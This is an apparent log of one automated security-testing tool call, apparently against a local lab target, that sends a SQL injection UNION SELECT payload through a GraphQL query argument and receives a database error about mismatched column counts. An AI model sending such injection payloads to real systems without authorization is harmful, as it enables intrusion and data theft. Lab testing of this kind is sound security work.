# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: sqli_union_col3
- **Call ID**: 3IiZm4FAT6kDUANe9TZBX1EYFtw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,3-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (307 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 76

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1,2,3-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 99ns, connect: 167.489µs, server: 6.122999ms, total: 6.515892ms
[info] response: HTTP/1.1 200 OK (body size: 186)
[info] response packet [size:312] saved to /home/djx/yakit-projects/temp/http-response-960796452.txt
[info] response packet (312 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 07:58:24 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 3}], "path": ["jobs"]}]}
``````````

## STDERR

(empty)
